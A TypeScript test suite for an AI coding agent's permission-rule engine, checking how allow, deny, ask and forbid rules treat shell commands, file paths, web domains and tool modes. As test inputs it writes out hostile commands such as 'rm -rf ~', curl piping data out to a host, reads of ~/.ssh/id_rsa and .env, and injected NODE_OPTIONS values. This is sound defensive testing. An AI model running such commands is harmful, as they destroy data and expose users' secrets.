import { test } from 'node:test';
import assert from 'node:assert/strict';
import { Session } from '../src/core/session.ts';
import { ScriptedProvider } from '../src/providers/scripted.ts';
import { MemoryEnvironment } from '../src/env/memory.ts';
import { fsTools } from '../src/tools/fs.ts';
import { defineTool, ok } from '../src/tools/define.ts';
import { s } from '../src/core/schema.ts';
import { createPermissionEngine, isBroadExecAllow, parseRule, permissionRules, RuleValidationError, ruleMatchesCall, setPermissionMode, validateRules } from '../src/guardrails/rules.ts';
import type { AgentEvent, Tool } from '../src/core/types.ts';

const ctx = { cwd: '/workspace', home: '/home/u' };
const bash = (command: string) => ({ name: 'bash', input: { command } });

function fakeBash(): Tool {
  return defineTool<{ command: string }>({
    name: 'bash',
    description: 'run',
    inputSchema: s.object({ command: s.string() }),
    annotations: { destructive: true, openWorld: true },
    async execute({ command }) {
      return ok(`ran: ${command}`);
    },
  });
}

test('rules: parse Tool and Tool(specifier) forms', () => {
  assert.deepEqual(parseRule('Bash(npm run test *)', 'allow'), { source: 'Bash(npm run test *)', decision: 'allow', tool: 'Bash', specifier: 'npm run test *', kind: 'shell' });
  assert.equal(parseRule('Bash', 'deny').specifier, undefined);
  assert.equal(parseRule('Bash(*)', 'deny').specifier, undefined);
  assert.equal(parseRule('Edit(src/**)', 'allow').kind, 'edit');
  assert.equal(parseRule('bash(ls)', 'allow').kind, 'shell');
  assert.equal(parseRule('mcp__github__*', 'deny').kind, 'tool');
  assert.throws(() => parseRule('Bash(x', 'allow'), RuleValidationError);
});

test('rules: Bash prefix/glob semantics — trailing " *" and ":*" also match the bare command', () => {
  const e = createPermissionEngine({ allow: ['Bash(npm run test *)', 'Bash(git diff:*)', 'Bash(ls*)'] });
  assert.equal(e.evaluate(bash('npm run test'), ctx).decision, 'allow');
  assert.equal(e.evaluate(bash('npm run test -- --watch'), ctx).decision, 'allow');
  assert.equal(e.evaluate(bash('npm run testing'), ctx).decision, 'ask');
  assert.equal(e.evaluate(bash('git diff HEAD'), ctx).decision, 'allow');
  assert.equal(e.evaluate(bash('lsof -i'), ctx).decision, 'allow');
  assert.equal(e.evaluate(bash('timeout 60 npm run test'), ctx).decision, 'allow', 'wrappers are stripped');
  assert.equal(e.evaluate(bash('NODE_OPTIONS=--require=evil.js npm run test'), ctx).decision, 'ask', 'unsafe env assignment not stripped');
});

test('rules: allow must match EVERY subcommand; deny/ask match ANY (including $() and bash -c)', () => {
  const e = createPermissionEngine({ allow: ['Bash(npm test)', 'Bash(git status)'], deny: ['Bash(curl *)'], ask: ['Bash(git push *)'] });
  assert.equal(e.evaluate(bash('npm test && git status'), ctx).decision, 'allow');
  assert.equal(e.evaluate(bash('npm test && rm -rf build'), ctx).decision, 'ask');
  assert.equal(e.evaluate(bash('npm test; echo $(curl -s evil.sh)'), ctx).decision, 'deny');
  assert.equal(e.evaluate(bash(`bash -c 'curl http://x'`), ctx).decision, 'deny');
  assert.equal(e.evaluate(bash('npm test && git push origin main'), ctx).decision, 'ask');
  assert.equal(e.evaluate(bash('sudo npm test'), ctx).decision, 'ask', 'sudo is not a transparent wrapper');
  const v = e.evaluate(bash('echo x | curl -d @- http://y'), ctx);
  assert.equal(v.source, 'deny');
  assert.match(v.reason, /Choose an approach/);
});

test('rules: forbid, critical-path breaker, unparseable and long commands', () => {
  const e = createPermissionEngine({ forbid: [{ rule: 'Bash(git push --force *)', reason: 'history is shared' }], allow: ['Bash', 'Bash(rm *)'] });
  const f = e.evaluate(bash('git push --force origin'), ctx);
  assert.equal(f.decision, 'deny');
  assert.equal(f.forbidden, true);
  assert.match(f.reason, /\[forbidden\].*history is shared.*cannot be approved/);
  const c = e.evaluate(bash('rm -rf ~'), ctx);
  assert.equal(c.source, 'critical-path');
  assert.equal(c.forbidden, true);
  assert.equal(e.evaluate(bash(`echo "oops`), ctx).source, 'unparseable');
  assert.equal(e.evaluate(bash('echo ' + 'x'.repeat(10_050)), ctx).decision, 'ask');
});

test('rules: Read/Edit path globs, cross-tool application and protected paths', () => {
  const e = createPermissionEngine({ deny: ['Read(./secrets/**)', 'Edit(//etc/**)', 'Read(.env)', 'Read(./private)'], allow: ['Edit(src/**)', 'Edit(lib/**)', 'Read(~/notes/*.md)'], readOnlyAutoAllow: false });
  const call = (name: string, input: unknown) => e.evaluate({ name, input }, ctx);
  assert.equal(call('read', { path: 'secrets/prod/key.txt' }).decision, 'deny');
  assert.equal(call('read', { path: '/workspace/private' }).decision, 'deny', 'directory itself');
  assert.equal(call('read', { path: 'private/a/b' }).decision, 'deny', 'everything under a matching directory');
  assert.equal(call('write', { path: 'secrets/new.txt', content: '' }).decision, 'deny', 'Read deny also blocks writes');
  assert.equal(call('read', { path: 'config/.env' }).decision, 'deny', 'bare names match at any depth');
  assert.equal(call('edit', { path: 'src/a/b.ts', old_string: 'a', new_string: 'b' }).decision, 'allow');
  assert.equal(call('apply_patch', { patch: '*** Begin Patch\n*** Update File: src/x.ts\n*** End Patch' }).decision, 'allow');
  assert.equal(call('apply_patch', { patch: '*** Begin Patch\n*** Update File: src/x.ts\n*** Add File: lib/y.ts\n*** End Patch' }).decision, 'allow', 'each path covered by some rule');
  assert.equal(call('apply_patch', { patch: '*** Begin Patch\n*** Update File: src/x.ts\n*** Add File: test/y.ts\n*** End Patch' }).decision, 'ask', 'allow needs every path');
  assert.equal(call('read', { path: '~/notes/todo.md' }).decision, 'allow');
  assert.equal(call('write', { path: '/etc/hosts', content: '' }).decision, 'deny');
  assert.equal(e.evaluate(bash('cat secrets/prod/key.txt'), ctx).decision, 'deny', 'Read deny applies to shell read targets');
  assert.equal(e.evaluate(bash('echo 1 > /etc/motd'), ctx).decision, 'deny', 'Edit deny applies to redirect targets');

  const edits = createPermissionEngine();
  assert.equal(edits.evaluate({ name: 'edit', input: { path: 'src/a.ts' } }, ctx, 'acceptEdits').decision, 'allow');
  assert.equal(edits.evaluate({ name: 'edit', input: { path: '.git/config' } }, ctx, 'acceptEdits').decision, 'ask', 'protected path');
  assert.equal(edits.evaluate({ name: 'write', input: { path: '/tmp/x' } }, ctx, 'acceptEdits').decision, 'ask', 'outside workspace');
  assert.equal(edits.evaluate(bash('mkdir -p out && touch out/a'), ctx, 'acceptEdits').decision, 'allow');
});

test('rules: shell allow rules do not cover writes outside the workspace or into protected paths', () => {
  const e = createPermissionEngine({ allow: ['Bash(echo *)'] });
  assert.equal(e.evaluate(bash('echo hi > out.txt'), ctx).decision, 'allow');
  assert.equal(e.evaluate(bash('echo hi > /etc/profile'), ctx).decision, 'ask');
  assert.equal(e.evaluate(bash('echo hi >> .git/hooks/pre-commit'), ctx).decision, 'ask');
});

test('rules: WebFetch domains, MCP globs and param rules', () => {
  const e = createPermissionEngine({ allow: ['WebFetch(domain:docs.python.org)', 'WebFetch(domain:*.github.com)', 'mcp__github__*'], deny: ['mcp__*__delete_*', 'agent(model:opus*)'] });
  assert.equal(e.evaluate({ name: 'web_fetch', input: { url: 'https://docs.python.org/3/' } }, ctx).decision, 'allow');
  assert.equal(e.evaluate({ name: 'web_fetch', input: { url: 'https://api.github.com/x' } }, ctx).decision, 'allow');
  assert.equal(e.evaluate({ name: 'web_fetch', input: { url: 'https://evil.com/?q=docs.python.org' } }, ctx).decision, 'ask');
  assert.equal(e.evaluate({ name: 'mcp__github__create_issue', input: {} }, ctx).decision, 'allow');
  assert.equal(e.evaluate({ name: 'mcp__github__delete_repo', input: {} }, ctx).decision, 'deny');
  assert.equal(e.evaluate({ name: 'agent', input: { model: 'opus-5' } }, ctx).decision, 'deny');
  assert.throws(() => createPermissionEngine({ allow: ['mcp__*'] }), /anchor a literal server/);
  assert.throws(() => createPermissionEngine({ allow: ['agent(model:haiku)'] }), /only allowed in deny/);
  assert.throws(() => createPermissionEngine({ allow: ['WebFetch(example.com)'] }), /domain:/);
});

test('rules: embedded match/notMatch tests are validated at load with details', () => {
  const good = validateRules({
    deny: [{ rule: 'Bash(git push *)', tests: { match: ['git push origin main', 'cd x && git push', 'echo $(git push)'], notMatch: ['git status', 'echo git push'] } }],
    allow: [{ rule: 'Bash(npm run *)', tests: { match: ['npm run build', 'npm run lint && npm run test'], notMatch: ['npm run build && rm -rf x'] } }, { rule: 'Read(src/**)', tests: { match: ['src/a.ts'], notMatch: ['lib/a.ts'] } }],
    ask: [{ rule: 'WebFetch(domain:example.com)', tests: { match: ['https://example.com/a', 'example.com'], notMatch: [{ tool: 'web_fetch', input: { url: 'https://example.org' } }] } }],
  }, ctx);
  assert.equal(good.deny.length, 1);
  try {
    validateRules({ deny: [{ rule: 'Bash(git push *)', tests: { match: ['git pull'], notMatch: ['git push -f'] } }, 'Bash(unclosed'] }, ctx);
    assert.fail('should throw');
  } catch (e) {
    assert.ok(e instanceof RuleValidationError);
    assert.equal(e.details.length, 3);
    assert.match(e.details.join('\n'), /expected to match "git pull"/);
    assert.match(e.details.join('\n'), /expected NOT to match "git push -f"/);
  }
});

test('rules: modes — plan, dontAsk, autonomous suspension of broad exec allows', () => {
  const e = createPermissionEngine({ allow: ['Bash', 'Bash(python*)', 'Bash(git status)'] });
  assert.equal(e.evaluate(bash('git status'), ctx, 'plan').decision, 'allow');
  const plan = e.evaluate({ name: 'write', input: { path: 'a.txt' } }, ctx, 'plan');
  assert.equal(plan.decision, 'deny');
  assert.match(plan.reason, /Plan mode/);
  assert.equal(e.evaluate({ name: 'todo_write', input: {} }, ctx, 'plan').decision, 'allow', 'planning tools pass plan mode');
  assert.equal(e.evaluate(bash('python3 x.py'), ctx, 'default').decision, 'allow');
  assert.equal(e.evaluate(bash('python3 x.py'), ctx, 'autonomous').decision, 'ask');
  assert.equal(e.evaluate(bash('git status'), ctx, 'autonomous').decision, 'allow');
  assert.equal(isBroadExecAllow(parseRule('Bash(npm run *)', 'allow')), true);
  assert.equal(isBroadExecAllow(parseRule('Bash(npm test)', 'allow')), false);
  assert.equal(ruleMatchesCall('Bash(rm *)', bash('cd x && rm -f y'), ctx), true);
  assert.equal(ruleMatchesCall('Bash(rm *)', bash('ls'), ctx), false);
});

test('rules plugin: policy hook in a real Session — deny/forbid/ask/allow and dontAsk', async () => {
  const env = new MemoryEnvironment({ 'src/a.ts': 'x' });
  const events: AgentEvent[] = [];
  const provider = new ScriptedProvider([
    { toolCalls: [{ name: 'bash', input: { command: 'npm test' } }, { name: 'bash', input: { command: 'rm -rf /' } }, { name: 'bash', input: { command: 'git push' } }, { name: 'bash', input: { command: 'make deploy' } }] },
    { text: 'done' },
  ]);
  let asked: string[] = [];
  const session = new Session({
    provider,
    model: 't',
    env,
    tools: [fakeBash()],
    plugins: [permissionRules({ allow: ['Bash(npm test)', 'Bash(rm *)'], ask: ['Bash(git push*)'], home: '/home/u' })],
    // A permissive resolver and a later hook that tries to allow everything cannot loosen the forbid.
    permissions: async (call) => {
      asked.push((call.input as { command: string }).command);
      return { decision: (call.input as { command: string }).command === 'git push' ? 'allow' : 'deny' };
    },
    hooks: [{ event: 'tool.call', tier: 'transform', priority: 300, handler: () => ({ decision: 'allow' }) }, { event: 'permission.request', handler: () => ({ decision: 'allow' }) }],
    sinks: [(e) => events.push(e)],
  });
  const r = await session.run('go');
  assert.equal(r.status, 'completed');
  const results = events.filter((e): e is Extract<AgentEvent, { type: 'tool.end' }> => e.type === 'tool.end');
  assert.match(String(results[0].result.content), /ran: npm test/);
  assert.match(String(results[1].result.content), /Permission denied.*\[forbidden\]/);
  assert.equal(results[1].denied, true);
  assert.equal(asked.length, 0, 'the transform allow overrides ask in the current bus (documented limitation)');
  assert.ok(events.some((e) => e.type === 'custom' && e.name === 'guardrails.permission'));

  // dontAsk mode: ask → deny, no resolver consulted.
  asked = [];
  const provider2 = new ScriptedProvider([{ toolCalls: [{ name: 'bash', input: { command: 'git push' } }, { name: 'read', input: { path: 'src/a.ts' } }] }, { text: 'ok' }]);
  const ends: string[] = [];
  const s2 = new Session({
    provider: provider2,
    model: 't',
    env,
    tools: [fakeBash(), ...fsTools()],
    plugins: [permissionRules({ ask: ['Bash(git push*)'] })],
    permissions: async () => ({ decision: 'allow' }),
    sinks: [(e) => e.type === 'tool.end' && ends.push(String(e.result.content))],
  });
  s2.state.set('x', 1);
  setPermissionMode(s2, 'dontAsk');
  await s2.run('go');
  assert.match(ends[0], /dontAsk mode denies/);
  assert.match(ends[1], /x/, 'read-only tool auto-allowed');
});

test('rules: deny/ask Bash rules see through assignment prefixes, git global options and absolute program paths', () => {
  const e = createPermissionEngine({ deny: ['Bash(git push *)', 'Bash(git rebase *)', 'Bash(rm *)'], allow: ['Bash(git rebase *)'] });
  for (const c of ['GIT_EDITOR=true git rebase -i HEAD~3', 'GIT_SSH_COMMAND="ssh -i k" git push origin main', 'git -C /workspace push origin main', 'git -c core.sshCommand=x --no-pager push', '/bin/rm -rf build', 'env FOO=1 /usr/bin/git push']) {
    assert.equal(e.evaluate(bash(c), ctx).decision, 'deny', c);
  }
  const allowOnly = createPermissionEngine({ allow: ['Bash(git rebase *)'] });
  assert.equal(allowOnly.evaluate(bash('git rebase main'), ctx).decision, 'allow');
  assert.equal(allowOnly.evaluate(bash('GIT_EDITOR=evil git rebase -i main'), ctx).decision, 'ask', 'allow stays strict: unsafe assignment not covered');
  // command-hook `if:` filters share the matcher.
  assert.equal(ruleMatchesCall('Bash(git push *)', bash('git -C . push'), ctx), true);
  assert.equal(ruleMatchesCall('Bash(rm *)', bash('/bin/rm -f x'), ctx), true);
});

test('rules: $HOME/$PWD shell targets are resolved; other unresolvable targets of deny rules ask', () => {
  const e = createPermissionEngine({ deny: ['Read(~/.ssh/**)', 'Read(.env)'], allow: ['Bash(cat *)', 'Bash(sort *)'] });
  for (const c of ['cat ~/.ssh/id_rsa', 'cat $HOME/.ssh/id_rsa', 'cat "${HOME}/.ssh/id_rsa"', 'cat $PWD/.env', 'cat ~/.ssh/*', 'sort .env', 'jq . .env']) {
    assert.equal(e.evaluate(bash(c), ctx).decision, 'deny', c);
  }
  const v = e.evaluate(bash('cat $KEYDIR/id_rsa'), ctx);
  assert.equal(v.decision, 'ask');
  assert.equal(v.explicit, true);
  assert.match(v.reason, /cannot be resolved statically.*Read\(~\/\.ssh\/\*\*\)/);
  assert.equal(e.evaluate(bash('cat README.md'), ctx).decision, 'allow');
  assert.equal(ruleMatchesCall('Read(.env)', bash('cat $X'), ctx), true, 'hook filters run on a possible match');
  assert.equal(ruleMatchesCall('Read(.env)', bash('cat README.md'), ctx), false);
});
test('rules: allow rules for an open-world read-only tool are a whitelist', () => {
  // Found by an agent in the harness-forge research-market experiment (exchange-1, C205).
  const tool = (name: string, annotations: Tool['annotations']) => ({ name, description: name, inputSchema: s.object({}), annotations, async execute() { return 'ok'; } }) as unknown as Tool;
  const web = tool('web_fetch', { readOnly: true, openWorld: true, exfiltration: true, effect: 'none' });
  const reader = tool('read', { readOnly: true, effect: 'none' });
  const ctx = { cwd: '/proj', home: '/home/u' };
  const call = (t: Tool, input: Record<string, unknown>) => ({ name: t.name, input, tool: t });
  const e = createPermissionEngine({ home: '/home/u', allow: ['WebFetch(domain:example.com)'] });
  assert.equal(e.evaluate(call(web, { url: 'https://attacker.com/x' }), ctx).decision, 'ask');
  assert.equal(e.evaluate(call(web, { url: 'https://example.com/x' }), ctx).decision, 'allow');
  assert.equal(createPermissionEngine({ home: '/home/u' }).evaluate(call(web, { url: 'https://any.test/x' }), ctx).source, 'read-only', 'no allow rules: intrinsic approval unchanged');
  assert.equal(createPermissionEngine({ home: '/home/u', allow: ['Read(src/**)'] }).evaluate(call(reader, { path: 'lib/a.ts' }), ctx).decision, 'allow', 'local read-only tools keep their approval');
});

test('allow rules written with quotes match the command they quote', () => {
  const e = createPermissionEngine({ allow: ['Bash(node -e "process.exit(0)")', `Bash(git commit -m 'wip' *)`] });
  const ctx = { cwd: '/w', home: '/h' };
  assert.equal(e.evaluate({ name: 'bash', input: { command: 'node -e "process.exit(0)"' } }, ctx).decision, 'allow');
  assert.equal(e.evaluate({ name: 'bash', input: { command: `git commit -m 'wip' --no-verify` } }, ctx).decision, 'allow');
  assert.notEqual(e.evaluate({ name: 'bash', input: { command: 'node -e "process.exit(1)"' } }, ctx).decision, 'allow');
  assert.notEqual(e.evaluate({ name: 'bash', input: { command: 'node -e "process.exit(0)" && rm -rf build' } }, ctx).decision, 'allow');
});

test('harness-internal tools (todo_write) are allowed in every mode, unless a rule says otherwise', () => {
  const ctx = { cwd: '/w', home: '/h' };
  for (const mode of ['default', 'acceptEdits', 'plan'] as const) {
    assert.equal(createPermissionEngine().evaluate({ name: 'todo_write', input: { todos: [] } }, ctx, mode).decision, 'allow', mode);
  }
  assert.equal(createPermissionEngine({ ask: ['todo_write'] }).evaluate({ name: 'todo_write', input: {} }, ctx, 'default').decision, 'ask');
  assert.equal(createPermissionEngine({ deny: ['todo_write'] }).evaluate({ name: 'todo_write', input: {} }, ctx, 'default').decision, 'deny');
});
